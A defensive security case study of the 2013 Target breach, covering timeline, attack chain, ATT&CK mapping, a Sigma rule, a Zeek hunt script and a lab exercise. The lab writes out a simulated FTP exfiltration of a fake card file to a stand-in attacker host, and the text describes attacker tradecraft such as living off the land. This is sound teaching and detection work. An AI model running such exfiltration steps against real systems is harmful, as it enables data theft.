# Target Data Breach (2013)

| | |
|---|---|
| **Date** | inside the network from about 12 November 2013; card theft 27 November to 15 December; disclosed 19 December 2013 |
| **CVE / CVSS** | none: no software vulnerability was involved. It was stolen vendor credentials, a flat network and missed alerts |
| **CISA KEV** | no |
| **Affected** | Target's US stores: Windows point-of-sale (POS) terminals and internal servers |
| **Bug class** | third-party credential theft, weak segmentation, a default account, alerts nobody acted on |
| **Impact** | about 40 million payment cards and about 70 million customer contact records stolen; an $18.5M settlement with 47 states and DC in 2017 |

## Timeline
- **2013 (autumn)**: at least two months before the breach, phishing email infects Fazio Mechanical
  Services, a small HVAC contractor in Pennsylvania, with credential-stealing malware (reported as
  Citadel). The attackers get Fazio's login to a Target vendor system.
- **2013-11-12**: the attackers first get into Target's internal network, according to
  *The New York Times* and the Texas Attorney General.
- **2013-11-15 to 11-28**: they test card-stealing malware on a few POS terminals. By **11-30** most
  of Target's POS terminals are infected.
- **2013-11-30**: the exfiltration malware is installed on internal servers. Target's FireEye
  system raises urgent alerts, and more come with the updates on 2 and 3 December. Symantec on the
  same server had flagged malicious behaviour around 28 November. Nobody acts on either.
- **2013-12-02**: stolen data starts leaving over FTP to outside drop servers. About 11 GB goes out
  over two weeks.
- **2013-12-12**: the US Department of Justice tells Target. The cards at risk are the ones used
  from 27 November to 15 December.
- **2013-12-18**: Brian Krebs reports the breach. Target confirms 40 million cards on **12-19**.
- **2014-01-10**: Target discloses that customers' names, addresses, phone numbers and email
  addresses were also stolen: up to 70 million records.
- **2014-03-26**: the US Senate Commerce Committee publishes its kill-chain analysis of the breach.
- **2017-05-23**: Target settles with 47 states and DC for $18.5 million and agrees to specific
  security controls.

## How it works
No exploit was needed at any step. Each stage used access the attackers had stolen or a
weakness in how the network was built:

1. **The vendor was the way in.** Fazio Mechanical had a login to a Target vendor system, reported
   as the Ariba external billing portal. Malware from a phishing email stole that login.
   Investigators told the Senate that Fazio used the free edition of an anti-malware product,
   which had no real-time protection.
2. **From the vendor portal to the network.** Public reports don't say exactly how the attackers
   got from a billing system into the internal network. The Senate report says only that it
   happened, and that the network wasn't segmented well enough to stop it.
3. **A default account.** Dell SecureWorks analysed the malware and found a hard-coded account,
   `Best1_user`, that belongs to a BMC Software monitoring product. The theory is that the
   attackers found a default account that was never changed and used it to move around.
4. **Card scraping on the till.** Card data is encrypted on the card network, but the POS software
   has it in memory as plain text for a moment while it handles a swipe. The malware, a variant of
   the BlackPOS family, ran as a Windows service with a name close to `svchost.exe`. It read the
   memory of the POS process in 10 MB chunks, picked out card track data, and wrote it to a file
   with a `.dll` name.
5. **Staging and exfiltration.** Each terminal copied its file to an internal server over a Windows
   file share, using the BMC account. A second component used PsExec to collect the files on that
   server and then ran Windows' built-in `ftp.exe` with a command script to upload them to outside
   servers. Later versions sent data only between 10:00 and 18:00 local time, when store traffic
   would hide it.

```mermaid
flowchart LR
  P[Phishing email<br/>to HVAC vendor] --> V[Vendor login<br/>stolen]
  V --> T[Target vendor portal]
  T -->|weak segmentation| N[Internal network]
  N -->|default BMC account| POS[POS terminals:<br/>memory scraper service]
  POS -->|SMB share| S[Internal staging server]
  S -->|ftp.exe -s: script| X[External drop servers]
  F[FireEye + Symantec alerts] -.->|not acted on| S
```

## Attack chain
| Step | What happened | ATT&CK |
|---|---|---|
| Initial access (vendor) | Phishing email installs credential-stealing malware at the HVAC contractor | [T1566 Phishing](https://attack.mitre.org/techniques/T1566/) |
| Initial access (Target) | Vendor's login used against Target's vendor-facing system | [T1199 Trusted Relationship](https://attack.mitre.org/techniques/T1199/), [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) |
| Lateral movement | Unchanged BMC product account, Windows admin shares, PsExec | [T1078.001 Default Accounts](https://attack.mitre.org/techniques/T1078/001/), [T1021.002 SMB/Windows Admin Shares](https://attack.mitre.org/techniques/T1021/002/), [T1569.002 Service Execution](https://attack.mitre.org/techniques/T1569/002/) |
| Persistence and hiding | Scraper installed as a service named like `svchost`; later component named "BladeLogic" after a BMC product | [T1543.003 Windows Service](https://attack.mitre.org/techniques/T1543/003/), [T1036.005 Match Legitimate Resource Name or Location](https://attack.mitre.org/techniques/T1036/005/) |
| Collection | Card track data read from the POS process's memory | [T1005 Data from Local System](https://attack.mitre.org/techniques/T1005/) |
| Staging | Each terminal's file copied to one internal server | [T1074.002 Remote Data Staging](https://attack.mitre.org/techniques/T1074/002/) |
| Exfiltration | `ftp.exe` uploads in plain text to outside drop servers | [T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/003/) |

## Use case: attacker side
This is an analysis of a crime, not a playbook. Keep any testing inside a scope you own; see
[ethics & legal](../../ethics-and-legal.md). In a real engagement, the lessons attackers take from
Target turn into things a red team is asked to test:

- **The weakest supplier is part of the attack surface.** A small contractor with free antivirus
  held a login to a big retailer. Third parties are in scope only when the contract says so.
- **Living off the land.** PsExec, file shares and `ftp.exe` were already on the systems or are
  normal admin tools, so nothing new had to pass application control.
- **Blending in.** Service names copied from real products, and uploads timed to busy hours.
- **Default accounts are a gift.** A product account left with its default name, and a password
  the attackers somehow learned, gave access to many machines.

## Use case: defender side
- **Signals that existed:** FireEye alerts on 30 November, 2 December and 3 December naming the
  malware and the drop servers; a Symantec detection on the same server; a new service on POS
  terminals; POS terminals opening SMB sessions to one server; `ftp.exe` running on a server;
  plain-text FTP uploads to the internet.
- **Mitigation:**
  - Give vendors their own isolated access path (a portal in a DMZ, or a jump host) with MFA. A
    vendor login should never reach the internal network.
  - Segment the cardholder-data environment so POS terminals can talk only to the payment
    servers they need.
  - Remove or rename default product accounts and rotate their passwords (PCI DSS 2.1 required
    this at the time).
  - Allow-list the applications that may run on POS terminals.
  - Allow-list outbound destinations: POS and back-end servers have no reason to reach the
    internet, let alone over FTP.
- **The process lesson:** the tools worked. Bloomberg Businessweek reported, and the Senate
  report repeats, that FireEye raised urgent alerts and even named the drop servers. The security
  team didn't act, and FireEye's option to delete the malware automatically had been turned off.
  An alert nobody owns is the same as no alert
  ([SOC triage](../../40-blue-team/soc-workflow-triage.md)).

### Detection in practice
The exfiltration step used Windows' own FTP client with a script file. Servers and tills almost
never need that. This Sigma rule catches it from Sysmon event 1 or Security event 4688:

```yaml
title: Built-in FTP Client Run With a Script File
id: 4c8e1f2a-9d37-4b6a-8e05-7a1c3f9d2b84
status: experimental
description: |
  Windows' ftp.exe run with -s:<file> reads its commands from a script, which is how the Target
  2013 exfiltration component pushed stolen card data out of the network. Servers and POS
  terminals almost never need an interactive or scripted FTP client.
references:
  - https://krebsonsecurity.com/wp-content/uploads/2014/01/Inside-a-Targeted-Point-of-Sale-Data-Breach.pdf
author: cyber-cookbook
date: 2026-12-02
tags:
  - attack.exfiltration
  - attack.t1048.003
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\ftp.exe'
    - OriginalFileName: 'ftp.exe'
  selection_script:
    CommandLine|contains|windash: ' -s:'
  condition: all of selection_*
falsepositives:
  - Legacy batch jobs that move files with scripted FTP; inventory them and move them to SFTP
level: high
```

On the network, the Senate report's advice was an allow-list of approved FTP servers. This hunt
reads a Zeek `ftp.log` and prints every upload to a server that isn't on the list:

```bash
#!/bin/bash
# ftp_out.sh ftp.log [approved.txt] - FTP uploads (STOR/APPE) to any server not on the approved list
# (one IP per line). Zeek TSV ftp.log. Prints time, source, destination, command and file.
approved=${2:-/dev/null}
zeek-cut -d ts id.orig_h id.resp_h command arg < "$1" |
  awk 'FILENAME != "-" { ok[$1]=1; next }
       ($4=="STOR" || $4=="APPE") && !($3 in ok) {
         printf "%s  %-15s -> %-15s %s %s\n", $1, $2, $3, $4, $5 }' "$approved" -
```

## Lab it
You rebuild the exfiltration step with a harmless file and catch it twice: on the host and on
the wire. Use only the isolated [home lab](../../lab/index.md).

1. **Read the Senate kill-chain report** (under Sources). For each of its "missed opportunities",
   write down the control you would put there and the log that would prove it worked.
2. **Check segmentation.** From a Linux VM that plays the vendor, scan the Windows VM that plays
   the till. Only the ports the till really needs should answer:
   `nmap -Pn -p 21,135,445,3389,5985 <windows-ip>`. Close the rest with Windows Firewall or
   nftables on the lab router ([firewalling](../../10-linux/firewalling-nftables-ufw.md)).
3. **Stage the "exfiltration".** On Kali, start a throwaway FTP server that accepts uploads:
   `sudo python3 -m pyftpdlib -p 21 -w -d /tmp/ftpdrop` (install `python3-pyftpdlib` if missing).
   On the Windows VM, with Sysmon running, write a `cmd.txt` that logs in as `anonymous`, then runs
   `put C:\lab\fake_cards.txt` and `quit`. The file holds made-up text only. Run
   `ftp -s:cmd.txt <kali-ip>`.
4. **Detect on the host.** Check the rule with
   `uvx --from sigma-cli sigma check ftp_script_upload.yml`, convert it for your SIEM
   ([detection engineering](../../40-blue-team/detection-engineering-sigma.md)) and find the
   Sysmon event 1 for `ftp.exe`.
5. **Detect on the wire.** With Zeek capturing on the lab bridge
   ([NSM with Zeek & Suricata](../../40-blue-team/nsm-zeek-suricata.md)), put your real file
   server's IP in `approved.txt` and run `./ftp_out.sh ftp.log approved.txt`.
6. **Expected output** (illustrative): the upload to the unapproved server stands out:

    ```text
    2026-12-02T11:00:00+0000  10.10.10.20     -> 10.10.10.66     STOR ftp://10.10.10.66/./fake_cards.txt
    ```

## Lessons
- Every supplier login is a path into you. Isolate vendor access, require MFA and log where each
  vendor account goes ([AD hardening](../../20-windows/ad-hardening.md)).
- A flat network turns one foothold into every till. Segment the systems that hold valuable
  data and filter east-west traffic
  ([lateral movement](../../20-windows/lateral-movement.md)).
- Default and service accounts need an owner, a changed name or password, and monitoring
  ([credential storage](../../20-windows/credential-storage.md)).
- Buying detection isn't enough. Every alert needs an owner, a runbook and an escalation path
  that someone follows
  ([incident response lifecycle](../../40-blue-team/incident-response-lifecycle.md)).
- Phishing a small supplier was the first step. Email defences and user reporting at your
  suppliers matter too
  ([email & phishing analysis](../../40-blue-team/email-phishing-analysis.md)).

## Sources
- [A "Kill Chain" Analysis of the 2013 Target Data Breach](https://web.archive.org/web/2020/https://www.commerce.senate.gov/services/files/24d3c229-4f2f-405d-b8db-a3a67f183883) (US Senate Committee on Commerce, Science and Transportation, majority staff report, 26 March 2014): the timeline, the vendor path and the missed alerts. Archived copy, because the Senate site blocks automated fetches
- [Inside a Targeted Point-of-Sale Data Breach](https://krebsonsecurity.com/wp-content/uploads/2014/01/Inside-a-Targeted-Point-of-Sale-Data-Breach.pdf) (Dell SecureWorks, 24 January 2014): analysis of the malware, including the scraper service, the BMC account, staging and `ftp.exe` exfiltration
- [Target Hackers Broke in Via HVAC Company](https://krebsonsecurity.com/2014/02/target-hackers-broke-in-via-hvac-company/) (Brian Krebs, 5 February 2014): the Fazio Mechanical link
- [Senate hearing: Protecting Personal Consumer Information from Cyber Attacks and Data Breaches](https://www.govinfo.gov/content/pkg/CHRG-113shrg92594/html/CHRG-113shrg92594.htm) (26 March 2014): testimony, including Target's
- [Texas Attorney General: $18.5 million multistate settlement](https://www.texasattorneygeneral.gov/news/releases/ag-paxton-announces-185-million-settlement-target-resolve-2013-data-breach) (23 May 2017) and the [Connecticut AG release](https://portal.ct.gov/ag/press-releases-archived/2017-press-releases/ag-jepsen-conn-leads-185m-settlement-with-target-corporation-over-2013-data-breach): the access date, the numbers and the required controls
- Not confirmed in public sources: exactly how the attackers moved from the vendor portal into the internal network, and how they learned the BMC account's password
